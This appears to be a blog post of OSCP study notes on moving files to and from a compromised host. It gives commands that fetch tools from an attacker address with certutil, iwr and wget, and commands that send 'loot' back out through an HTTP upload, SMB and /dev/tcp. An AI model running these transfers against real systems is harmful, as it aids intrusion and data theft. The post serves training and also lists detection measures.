---
lang: en
title: "Moving files between Kali, Linux and Windows"
date: 2026-12-27 10:00:00 +0100
categories: [OSCP Notes, File Transfer]
tags: [oscp, file-transfer, windows, linux]
description: "HTTP, SMB, SSH and plain text: which one to pick, in both directions, and how to check that the file arrived whole."
---

## When to use this

As soon as you have a shell and need to bring a tool to the target, or bring a file back. Here, `10.10.14.5` is your machine.

## Quick commands

Serve a folder on your side:

```bash
mkdir -p ~/share && cd ~/share
python3 -m http.server 80
```

Download on Windows, three ways that do not depend on each other:

```powershell
iwr http://10.10.14.5/tool.exe -OutFile C:\Users\Public\tool.exe -UseBasicParsing
curl.exe -o C:\Users\Public\tool.exe http://10.10.14.5/tool.exe
certutil -urlcache -split -f http://10.10.14.5/tool.exe C:\Users\Public\tool.exe
```

Download on Linux:

```bash
wget http://10.10.14.5/tool -O /tmp/tool
curl http://10.10.14.5/tool -o /tmp/tool
```

Always compare the fingerprints, on one side and on the other:

```bash
sha256sum tool.exe
```

```powershell
Get-FileHash C:\Users\Public\tool.exe
```

## How it works

The direction decides who runs the server. In most cases, it is you, because the target can go out more easily than you can come in.

| Situation | Method |
|---|---|
| HTTP goes out | web server, the simplest |
| Windows to Windows or internal network | SMB |
| You have SSH access | `scp` |
| WinRM session | `upload` and `download` in evil-winrm |
| Only text passes | Base64 |
| No direct route | the same methods, through a [Ligolo-ng tunnel](/posts/pivoting-with-ligolo-ng/) |

### Bringing a file back

`http.server` only sends files. To receive some:

```bash
pipx install uploadserver
uploadserver 8000
```

```powershell
curl.exe -X POST http://10.10.14.5:8000/upload -F "files=@C:\Users\Public\loot.zip"
```

### SMB

Give the share a user name and a password: recent Windows versions refuse guest access.

```bash
impacket-smbserver share ~/share -smb2support -username lab -password lab
```

```bat
net use \\10.10.14.5\share /user:lab lab
copy \\10.10.14.5\share\tool.exe C:\Users\Public\
copy C:\Users\Public\loot.zip \\10.10.14.5\share\
net use \\10.10.14.5\share /delete
```

### SSH and netcat

```bash
scp tool user@10.10.10.20:/tmp/
scp user@10.10.10.20:/tmp/loot.zip .
```

Without SSH, listen on your side (first line), then send from the target with Bash alone (second line):

```bash
nc -lvnp 4444 > loot.zip
cat loot.zip > /dev/tcp/10.10.14.5/4444
```

### When only text passes

```bash
base64 -w 0 tool.exe > tool.b64
```

```powershell
[IO.File]::WriteAllBytes("C:\Users\Public\tool.exe", [Convert]::FromBase64String("<BASE64>"))
[Convert]::ToBase64String([IO.File]::ReadAllBytes("C:\Users\Public\loot.zip"))
```

A `cmd.exe` command line stops at 8,191 characters: this is for small files, or for sending in pieces.

## Common mistakes

- **`curl` in Windows PowerShell.** It is an alias of `Invoke-WebRequest`. Write `curl.exe`.
- **A 0-byte file, or one that is too small.** The download saved an error page, or stopped. Check the fingerprint before looking for another cause.
- **Serving your home folder.** Everything in it becomes readable on the network. Use a dedicated folder.
- **A folder where you cannot write.** `C:\Users\Public` and `/tmp` are good defaults. `/dev/shm` helps if `/tmp` forbids execution.
- **32 or 64 bits.** A tool that refuses to start may have arrived intact, but for another architecture.

## Detection and mitigation

- Filter outbound traffic: a server has no reason to reach any address in HTTP or SMB.
- Watch `certutil`, `bitsadmin` and PowerShell when they download files, and the programs started from public or temporary folders.
- Enable PowerShell Script Block Logging (event 4104).
- Use application control (WDAC or AppLocker) so that a transferred file cannot run.

## References

- [uploadserver](https://github.com/Densaugeo/uploadserver)
- [LOLBAS](https://lolbas-project.github.io/)
- [MITRE ATT&CK T1105: Ingress Tool Transfer](https://attack.mitre.org/techniques/T1105/)
